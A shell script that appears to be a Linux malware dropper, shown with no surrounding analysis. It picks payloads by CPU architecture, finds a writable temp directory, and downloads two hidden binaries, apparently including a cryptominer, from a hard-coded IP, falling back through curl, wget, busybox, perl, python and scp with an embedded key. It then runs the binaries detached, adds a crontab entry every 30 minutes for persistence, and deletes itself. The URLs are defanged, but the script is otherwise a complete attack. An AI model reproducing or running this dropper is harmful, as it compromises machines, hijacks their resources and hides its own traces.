#!/bin/sh
B="hxxp://45.146.91[.]110/s03"
N="hxxp://45.146.91[.]110/m02"
A=$(uname -m)
case "$A" in
  x86_64|amd64) A="e1";X="miad64" ;;
  i686|i386) A="e2";X="miad32" ;;
  aarch64|arm64) A="e3";X="miar64" ;;
  armv7l|armv6l) A="e4";X="miar32" ;;
  *) exit 1 ;;
esac
D=""
for d in /var/tmp /tmp /dev/shm .; do
  t="$d/.t$$"
  printf '#!/bin/sh\nexit 0' > "$t" 2>/dev/null && chmod +x "$t" 2>/dev/null && "$t" 2>/dev/null && { rm -f "$t"; D="$d"; break; }
  rm -f "$t" 2>/dev/null
done
[ -z "$D" ] && exit 1
R=$(head -c4 /dev/urandom 2>/dev/null|od -An -tx1|tr -d ' \n'||echo $$)
M="$D/.$R"
E="$D/.${R}e"
K="$D/.${R}k"
dl() {
  O="$1"; U="$2"
  curl -fsSLo "$O" "$U" 2>/dev/null && return 0
  wget -qO "$O" "$U" 2>/dev/null && return 0
  busybox wget -qO "$O" "$U" 2>/dev/null && return 0
  perl -MHTTP::Tiny -e 'open F,">",$ARGV[0];print F HTTP::Tiny->new->get($ARGV[1])->{content}' "$O" "$U" 2>/dev/null && return 0
  python3 -c "import urllib.request,sys;open(sys.argv[1],'wb').write(urllib.request.urlopen(sys.argv[2]).read())" "$O" "$U" 2>/dev/null && return 0
  scp -qo StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -i "$K" -P "56722" "dlr@45.146.91[.]110:$3" "$O" 2>/dev/null && return 0
  return 1
}
cat > "$K" << 'EOFKEY'
<chiave privata omessa>
EOFKEY
chmod 600 "$K"
BP="s03"
NP="m02"
dl "$M" "$N/$X" "/pub/$NP/$X"
dl "$E" "$B/$A" "/pub/$BP/$A"
rm -f "$K" 2>/dev/null
chmod +x "$M" "$E" 2>/dev/null
[ -x "$M" ] && setsid "$M" </dev/null >/dev/null 2>&1 &
[ -x "$E" ] && setsid "$E" </dev/null >/dev/null 2>&1 &
if [ -x "$M" ]; then
  C="*/30 * * * * $M >/dev/null 2>&1"
  (crontab -l 2>/dev/null | grep -qF "$M") || (crontab -l 2>/dev/null; echo "$C") | crontab - 2>/dev/null
fi
rm -f "$0" 2>/dev/null
